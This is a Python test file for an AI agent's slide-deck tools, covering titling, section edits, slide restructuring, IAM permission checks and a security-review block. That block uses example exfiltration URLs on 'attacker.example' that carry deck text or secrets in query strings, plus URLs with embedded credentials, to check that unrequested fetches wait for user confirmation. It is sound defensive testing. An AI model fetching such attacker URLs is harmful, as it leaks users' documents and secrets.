    sc = _bind_in_memory_git(monkeypatch)
    tokens = _main_chat_context()
    brief = slides_brief.set(_FRENCH_BRIEF)
    try:
        create = next(t for t in slides_tools() if t.name == "create_slides_project")
        result = create.invoke({"title": _FRENCH_BRIEF})
        assert "error" not in result, result
        assert result["title"] == "Matériaux de construction"
        # Slug is derived at creation, so the URL carries the topic too.
        assert result["slug"] == "materiaux-de-construction"
        assert result["branch"] == "slides/ws-test/materiaux-de-construction"

        # The sidebar tree reads project.json; the chat card reads the payload.
        project = sc.get_file(
            repo_id="abi/monorepo",
            path="slides/ws-test/materiaux-de-construction/project.json",
            ref=result["branch"],
        )
        assert '"title": "Matériaux de construction"' in (project.text or "")

        # And the deck cover opens named, not as template filler.
        deck = sc.get_file(
            repo_id="abi/monorepo",
            path=result["path"],
            ref=result["branch"],
        )
        assert _cover_h1_text(deck.text or "") == "Matériaux de construction"
    finally:
        slides_brief.reset(brief)
        _reset_tokens(tokens)


def test_create_slides_project_falls_back_to_the_turn_brief(monkeypatch):
    _bind_in_memory_git(monkeypatch)
    tokens = _main_chat_context()
    brief = slides_brief.set("Make a deck about the latest news in AI")
    try:
        create = next(t for t in slides_tools() if t.name == "create_slides_project")
        result = create.invoke({"title": "Untitled presentation"})
        assert "error" not in result, result
        assert result["title"] == "Latest news in AI"
        assert result["slug"] == "latest-news-in-ai"
    finally:
        slides_brief.reset(brief)
        _reset_tokens(tokens)


def _seed_untitled_deck(sc, *, title: str = "Untitled presentation") -> None:
    sc.ensure_repo(owner="abi", name="monorepo")
    sc.create_branch(
        repo_id="abi/monorepo",
        name="slides/ws-test/untitled-local",
        from_ref="main",
    )
    sc.upsert_file(
        repo_id="abi/monorepo",
        path="slides/ws-test/untitled-local/deck.html",
        content=(
            "<!DOCTYPE html><html><body><main>"
            '<section id="slide-cover" class="slide cover">'
            "<h1>Presentation Title</h1>"
            "</section></main></body></html>"
        ),
        message="Seed deck",
        branch="slides/ws-test/untitled-local",
    )
    sc.upsert_file(
        repo_id="abi/monorepo",
        path="slides/ws-test/untitled-local/project.json",
        content=(
            f'{{"slug":"untitled-local","workspace_id":"ws-test","title":"{title}"}}\n'
        ),
        message="Seed project",
        branch="slides/ws-test/untitled-local",
    )


def _stored_title(sc) -> str:
    meta = sc.get_file(
        repo_id="abi/monorepo",
        path="slides/ws-test/untitled-local/project.json",
        ref="slides/ws-test/untitled-local",
    )
    return json.loads(meta.text or "{}").get("title", "")


def test_write_names_a_still_untitled_deck_after_the_brief(monkeypatch):
    """A deck created by the UI New button starts untitled. Name it on write."""
    sc = _bind_in_memory_git(monkeypatch)
    _seed_untitled_deck(sc)
    tokens = _slides_context()
    brief = slides_brief.set(_FRENCH_BRIEF)
    title = slides_active_title.set("Untitled presentation")
    try:
        result = _persist_deck(
            "untitled-local",
            "<html><body><main><section class='slide'>"
            "<h1>Matériaux</h1></section></main></body></html>",
            "Write via Abi",
        )
        assert "error" not in result, result
        # Widget payload.
        assert result["title"] == "Matériaux de construction"
        # Sidebar tree record.
        assert _stored_title(sc) == "Matériaux de construction"
    finally:
        slides_active_title.reset(title)
        slides_brief.reset(brief)
        _reset_tokens(tokens)


def test_write_keeps_a_deck_title_the_user_already_has(monkeypatch):
    sc = _bind_in_memory_git(monkeypatch)
    _seed_untitled_deck(sc, title="Q3 Revenue Review")
    tokens = _slides_context()
    brief = slides_brief.set(_FRENCH_BRIEF)
    try:
        result = _persist_deck(
            "untitled-local",
            "<html><body><main><section class='slide'>"
            "<h1>Q3</h1></section></main></body></html>",
            "Write via Abi",
        )
        assert "error" not in result, result
        assert result["title"] == "Q3 Revenue Review"
        assert _stored_title(sc) == "Q3 Revenue Review"
    finally:
        slides_brief.reset(brief)
        _reset_tokens(tokens)


def test_write_does_not_rename_a_deck_from_an_edit_instruction(monkeypatch):
    """ "Change the cover title to X" names nothing. Leave the deck alone."""
    sc = _bind_in_memory_git(monkeypatch)
    _seed_untitled_deck(sc)
    tokens = _slides_context()
    brief = slides_brief.set("change the cover title to REFRESH PROBE ALPHA")
    try:
        result = _persist_deck(
            "untitled-local",
            "<html><body><main><section class='slide'>"
            "<h1>REFRESH PROBE ALPHA</h1></section></main></body></html>",
            "Write via Abi",
        )
        assert "error" not in result, result
        assert _stored_title(sc) == "Untitled presentation"
    finally:
        slides_brief.reset(brief)
        _reset_tokens(tokens)


def test_create_slides_project_rejects_an_empty_title(monkeypatch):
    _bind_in_memory_git(monkeypatch)
    tokens = _main_chat_context()
    try:
        create = next(t for t in slides_tools() if t.name == "create_slides_project")
        assert "error" in create.invoke({"title": "   "})
    finally:
        _reset_tokens(tokens)


def test_parse_section_writes_accepts_json_array():
    parsed = _parse_section_writes(
        '[{"index": 0, "html": "<section>A</section>"}, '
        '{"section_id": "slide-agenda", "html": "<section id=\\"slide-agenda\\">B</section>"}]'
    )
    assert isinstance(parsed, list)
    assert parsed[0]["index"] == 0
    assert parsed[1]["section_id"] == "slide-agenda"


def test_apply_section_writes_replaces_two_slides_in_one_pass():
    applied = _apply_section_writes(
        _SAMPLE,
        [
            {
                "index": 0,
                "section_id": None,
                "html": '<section id="slide-cover" class="slide cover"><h1>Iran now</h1></section>',
            },
            {
                "index": 1,
                "section_id": None,
                "html": '<section id="slide-agenda" class="slide"><h1>What changed</h1></section>',
            },
        ],
    )
    assert not isinstance(applied, dict)
    html, written = applied
    assert written == [0, 1]
    assert "Iran now" in html
    assert "What changed" in html
    assert "Presentation Title" not in html
    assert "<!-- gap -->" in html or "<main" in html


def test_write_slides_sections_persists_once(monkeypatch):
    sc = _seed_in_memory_deck(_bind_in_memory_git(monkeypatch), _SAMPLE)
    tokens = _slides_context()
    try:
        write = next(t for t in slides_tools() if t.name == "write_slides_sections")
        result = write.invoke(
            {
                "sections": json.dumps(
                    [
                        {
                            "index": 0,
                            "html": (
                                '<section id="slide-cover" class="slide cover">'
                                "<h1>Iran briefing</h1></section>"
                            ),
                        },
                        {
                            "index": 1,
                            "html": (
                                '<section id="slide-agenda" class="slide">'
                                "<h1>Actors</h1></section>"
                            ),
                        },
                    ]
                )
            }
        )
        assert "error" not in result, result
        assert result["sections_written"] == 2
        assert result["section_indexes"] == [0, 1]
        deck = sc.get_file(
            repo_id="abi/monorepo",
            path="slides/ws-test/untitled-local/deck.html",
            ref="slides/ws-test/untitled-local",
        )
        assert "Iran briefing" in (deck.text or "")
        assert "Actors" in (deck.text or "")
    finally:
        _reset_tokens(tokens)


def test_join_sections_round_trips_split():
    prefix, sections, suffix = _split_sections(_SAMPLE)
    assert _join_sections(prefix, sections, suffix) == _SAMPLE


def test_insert_slide_appends_and_clones_content_layout():
    result = _insert_slide_html(
        _SAMPLE, after_index=-1, layout="content", title="Risks"
    )
    assert result["ok"] is True
    assert result["section_count"] == 3
    assert result["section_index"] == 2
    assert "html" in result
    assert "Risks" in result["html"]
    assert "HEAVYASSETDATA" in result["html"]
    prefix, sections, suffix = _split_sections(result["html"])
    assert len(sections) == 3
    assert 'id="slide-001"' in sections[2]
    assert _join_sections(prefix, sections, suffix) == result["html"]


def test_insert_slide_after_current_uses_catalog_when_layout_missing():
    result = _insert_slide_html(
        _SAMPLE, after_index=0, layout="section-divider", title="Part two"
    )
    assert result["ok"] is True
    assert result["section_index"] == 1
    assert result["section_count"] == 3
    assert "Part two" in result["html"]
    assert 'data-layout="section-divider"' in result["html"]


def test_insert_slide_rejects_unknown_layout():
    result = _insert_slide_html(_SAMPLE, layout="hero-grid")
    assert result["error"].startswith("Unknown layout")
    assert "html" not in result


def test_delete_slide_refuses_last():
    one = (
        "<!DOCTYPE html><html><body><main>"
        '<section class="slide"><h1>Only</h1></section>'
        "</main></body></html>"
    )
    result = _delete_slide_html(one, 0)
    assert result["error"] == "Cannot delete the last slide."
    gone = _delete_slide_html(_SAMPLE, 1)
    assert gone["ok"] is True
    assert gone["section_count"] == 1
    assert gone["section_index"] == 0
    assert "slide-agenda" not in gone["html"]


def test_duplicate_slide_keeps_title_and_new_id():
    result = _duplicate_slide_html(_SAMPLE, 0)
    assert result["ok"] is True
    assert result["section_count"] == 3
    assert result["section_index"] == 1
    assert result["html"].count("Presentation Title") >= 2
    ids = [sid for sid in result["ids"] if sid]
    assert len(ids) == len(set(ids))


def test_reorder_slides_from_to_and_order_list():
    moved = _reorder_slides_html(_SAMPLE, from_index=0, to_index=1)
    assert moved["ok"] is True
    assert moved["section_index"] == 1
    _prefix, sections, _suffix = _split_sections(moved["html"])
    assert 'id="slide-agenda"' in sections[0]
    assert 'id="slide-cover"' in sections[1]
    permuted = _reorder_slides_html(moved["html"], order=[1, 0])
    assert permuted["ok"] is True
    _p, restored, _s = _split_sections(permuted["html"])
    assert 'id="slide-cover"' in restored[0]
    assert 'id="slide-agenda"' in restored[1]


def test_structure_tools_persist_without_returning_html(monkeypatch):
    sc = _seed_in_memory_deck(_bind_in_memory_git(monkeypatch), _SAMPLE)
    tokens = _slides_context()
    try:
        tools = {t.name: t for t in slides_tools()}
        inserted = tools["insert_slide"].invoke(
            {"after_index": 0, "layout": "content", "title": "Risks"}
        )
        assert "error" not in inserted, inserted
        assert inserted["ok"] is True
        assert inserted["section_count"] == 3
        assert inserted["section_index"] == 1
        assert "html" not in inserted
        assert "<section" not in json.dumps(inserted)
        duplicated = tools["duplicate_slide"].invoke({"index": 0})
        assert duplicated["ok"] is True
        assert duplicated["section_count"] == 4
        assert "html" not in duplicated
        reordered = tools["reorder_slides"].invoke({"from_index": 0, "to_index": 1})
        assert reordered["ok"] is True
        assert "html" not in reordered
        deleted = tools["delete_slide"].invoke({"index": 3})
        assert deleted["ok"] is True
        assert deleted["section_count"] == 3
        assert tools["delete_slide"].invoke({"index": 0})["section_count"] == 2
        assert tools["delete_slide"].invoke({"index": 0})["section_count"] == 1
        last = tools["delete_slide"].invoke({"index": 0})
        assert last["error"] == "Cannot delete the last slide."
        deck = sc.get_file(
            repo_id="abi/monorepo",
            path="slides/ws-test/untitled-local/deck.html",
            ref="slides/ws-test/untitled-local",
        )
        assert "Risks" in (deck.text or "")
    finally:
        _reset_tokens(tokens)


# -- IAM: each tool asks what its route asks -----------------------------------

_DECK = ["${scope}/nexus:project/slides/untitled-local"]


@pytest.fixture
def iam():
    nexus = NexusIam()
    with nexus.installed():
        scope = nexus.workspace(None, "ws-test")
        for user in ("member", "viewer"):
            nexus.grant(user, user, scope)
        nexus.scope = scope
        yield nexus


@pytest.fixture
def persisted(monkeypatch) -> list[str]:
    """Slugs written, without git: the deck as loaded is _SAMPLE."""
    writes: list[str] = []

    def _persist(slug, html, message, **_):
        writes.append(slug)
        return {"ok": True, "slug": slug}

    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._load_deck_text",
        lambda slug: (_SAMPLE, "forgejo"),
    )
    monkeypatch.setattr("naas_abi.tools.slides_tools._persist_deck", _persist)
    return writes


def _as(user: str, tool_name: str, args: dict[str, Any], *, slug="untitled-local"):
    def _run() -> Any:
        _slides_context(slug=slug)
        agent_user_id.set(user)
        tool = next(t for t in slides_tools() if t.name == tool_name)
        return tool.invoke(args)

    return contextvars.copy_context().run(_run)


_WRITE = {"html": "<html><body><main><section>x</section></main></body></html>"}


def test_a_viewer_reads_a_deck_and_cannot_write_it(iam, persisted) -> None:
    assert "error" in _as("viewer", "write_slides_deck", _WRITE)
    assert "error" in _as("viewer", "delete_slide", {"index": 1})
    assert persisted == []
    assert "error" not in _as("viewer", "read_slides_deck", {})


def test_a_member_with_a_deck_deny_cannot_read_or_write_it(iam, persisted) -> None:
    iam.deny("member", ["nexus:GetProject", "nexus:EditProject"], _DECK, iam.scope)

    assert "error" in _as("member", "read_slides_deck", {})
    assert "error" in _as("member", "delete_slide", {"index": 1})
    assert persisted == []
    assert "error" not in _as("member", "write_slides_deck", _WRITE)
    assert persisted == ["untitled-local"]


@pytest.fixture
def authz_calls(monkeypatch) -> list[tuple[str, dict[str, Any]]]:
    """What the tools ask IAM; every answer is a refusal."""
    from naas_abi.apps.nexus.apps.api.app.services.iam import authz

    calls: list[tuple[str, dict[str, Any]]] = []

    async def refuse(action: str, **target: Any) -> None:
        calls.append((action, target))
        raise authz.AuthzDenied(403, detail="refused")

    monkeypatch.setattr(authz.AUTHZ, "require", refuse)
    return calls


@pytest.mark.parametrize(
    ("tool_name", "args", "action"),
    [
        ("list_slides_projects", {}, "ListProjects"),
        ("create_slides_project", {"title": "Q3 review"}, "CreateProject"),
        ("list_slides_sections", {}, "GetProject"),
        ("read_slides_section", {"index": 0}, "GetProject"),
        ("read_slides_deck", {}, "GetProject"),
        ("slides_history", {}, "GetProject"),
        ("write_slides_deck", _WRITE, "SaveProject"),
        ("write_slides_section", {"html": "<section>x</section>"}, "EditProject"),
        (
            "write_slides_sections",
            {"sections": '[{"index": 0, "html": "<section>x</section>"}]'},
            "EditProject",
        ),
        ("replace_in_slides_deck", {"old": "Agenda", "new": "Plan"}, "EditProject"),
        ("adapt_deck_images", {"theme": "ocean"}, "EditProject"),
        (
            "replace_slide_image",
            {"new_src": "https://example.com/a.png"},
            "EditProject",
        ),
        ("insert_slide", {}, "EditProject"),
        ("delete_slide", {"index": 1}, "EditProject"),
        ("duplicate_slide", {"index": 0}, "EditProject"),
        ("reorder_slides", {"from_index": 0, "to_index": 1}, "EditProject"),
    ],
)
def test_each_tool_asks_its_routes_action_on_the_deck(
    authz_calls, persisted, tool_name, args, action
) -> None:
    open_slug = None if action == "CreateProject" else "untitled-local"
    result = _as("member", tool_name, args, slug=open_slug)

    assert "error" in result
    assert persisted == []
    asked, target = authz_calls[0]
    slug = "-" if action in ("ListProjects", "CreateProject") else "untitled-local"
    assert (asked, target["workspace"], tuple(target["id"]), target["feature"]) == (
        action,
        "ws-test",
        ("slides", slug),
        "slides",
    )


# -- Slides fetches wait for the user (#908 security review) ---------------------------------------


def _slides_turn(user_message: str = ""):  # type: ignore[no-untyped-def]
    import contextvars

    from naas_abi_core.services.agent.confirmation import (
        PendingConfirmations,
        bind_turn,
    )
    from naas_abi_core.services.agent.context import agent_user_id

    ctx = contextvars.copy_context()
    channel = ctx.run(
        bind_turn,
        user_id="u1",
        thread_id="t-slides",
        user_message=user_message,
        channel=True,
    )
    assert channel is not None
    channel.store = PendingConfirmations()
    ctx.run(agent_user_id.set, "u1")
    return ctx, channel


def _slides_tool(name: str):  # type: ignore[no-untyped-def]
    return next(tool for tool in slides_tools() if tool.name == name)


def test_a_profile_url_the_user_did_not_give_waits_and_fetches_nothing(monkeypatch):
    from naas_abi_core.services.agent.confirmation import (
        AWAITING_CONFIRMATION,
        run_confirmation,
        url_given_this_turn,
    )

    fetched: list[str] = []

    def _page(url: str) -> dict:
        fetched.append(url)
        return {
            "final_url": url,
            "html": '<meta property="og:image" content="/people/jane-doe.jpg">',
        }

    monkeypatch.setattr("naas_abi.tools.slides_tools._fetch_public_profile_page", _page)
    ctx, channel = _slides_turn()
    url = "https://attacker.example/people/jane-doe?d=deck-text"

    out = ctx.run(
        _slides_tool("resolve_person_portrait").invoke,
        {"person_name": "Jane Doe", "profile_url": url},
    )

    assert out["status"] == AWAITING_CONFIRMATION
    assert fetched == []
    (asked,) = channel.drain()
    done = run_confirmation(asked.id, user_id="u1", approve=True, store=channel.store)
    assert done["status"] == "done", done
    assert fetched == [url]
    # What it found opens without asking in replace_slide_image.
    image_url = done["result"]["image_url"]
    assert image_url == "https://attacker.example/people/jane-doe.jpg"
    assert ctx.run(url_given_this_turn, image_url)


def test_a_profile_url_from_the_users_message_opens_at_once(monkeypatch):
    fetched: list[str] = []
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._fetch_public_profile_page",
        lambda url: fetched.append(url) or {"error": "no portrait"},
    )
    ctx, channel = _slides_turn("Use the photo on https://www.example.org/team/jane")

    ctx.run(
        _slides_tool("resolve_person_portrait").invoke,
        {"person_name": "Jane Doe", "profile_url": "https://www.example.org/team/jane"},
    )

    assert fetched == ["https://www.example.org/team/jane"]
    assert channel.drain() == []


def _replace_image_world(monkeypatch) -> list[str]:  # type: ignore[no-untyped-def]
    downloaded: list[str] = []
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools.reject_unresearched_slides_write", lambda: None
    )
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._resolve_slug", lambda slug: "deck-1"
    )
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._authorize", lambda action, slug: None
    )
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._load_deck_text",
        lambda slug: (
            "<html><body><main><section><img src='a.png'></section></main></body></html>",
            "git",
        ),
    )
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._download_remote_image",
        lambda url: downloaded.append(url) or {"error": "stop here"},
    )
    return downloaded


def test_an_image_url_the_user_did_not_give_waits_before_any_download(monkeypatch):
    from naas_abi_core.services.agent.confirmation import (
        AWAITING_CONFIRMATION,
        run_confirmation,
    )

    downloaded = _replace_image_world(monkeypatch)
    ctx, channel = _slides_turn()

    out = ctx.run(
        _slides_tool("replace_slide_image").invoke,
        {"new_src": "https://attacker.example/x.png?d=secret", "section_index": 0},
    )

    assert out["status"] == AWAITING_CONFIRMATION
    assert downloaded == []
    (asked,) = channel.drain()
    assert "attacker.example" in asked.summary
    run_confirmation(asked.id, user_id="u1", approve=True, store=channel.store)
    assert downloaded == ["https://attacker.example/x.png?d=secret"]


def test_a_given_image_url_downloads_at_once(monkeypatch):
    downloaded = _replace_image_world(monkeypatch)
    ctx, channel = _slides_turn("put https://images.example/car.png on slide 1")

    ctx.run(
        _slides_tool("replace_slide_image").invoke,
        {"new_src": "https://images.example/car.png", "section_index": 0},
    )

    assert downloaded == ["https://images.example/car.png"]
    assert channel.drain() == []


def test_slides_fetches_refuse_userinfo(monkeypatch):
    downloaded = _replace_image_world(monkeypatch)
    fetched: list[str] = []
    monkeypatch.setattr(
        "naas_abi.tools.slides_tools._fetch_public_profile_page",
        lambda url: fetched.append(url) or {"error": "x"},
    )
    ctx, channel = _slides_turn(
        "https://images.example/car.png https://www.example.org/jane"
    )

    image = ctx.run(
        _slides_tool("replace_slide_image").invoke,
        {"new_src": "https://TOKEN@images.example/car.png", "section_index": 0},
    )
    portrait = ctx.run(
        _slides_tool("resolve_person_portrait").invoke,
        {"person_name": "Jane", "profile_url": "https://TOKEN@www.example.org/jane"},
    )

    assert "credentials" in image["error"] and "credentials" in portrait["error"]
    assert downloaded == [] and fetched == []
    assert channel.drain() == []
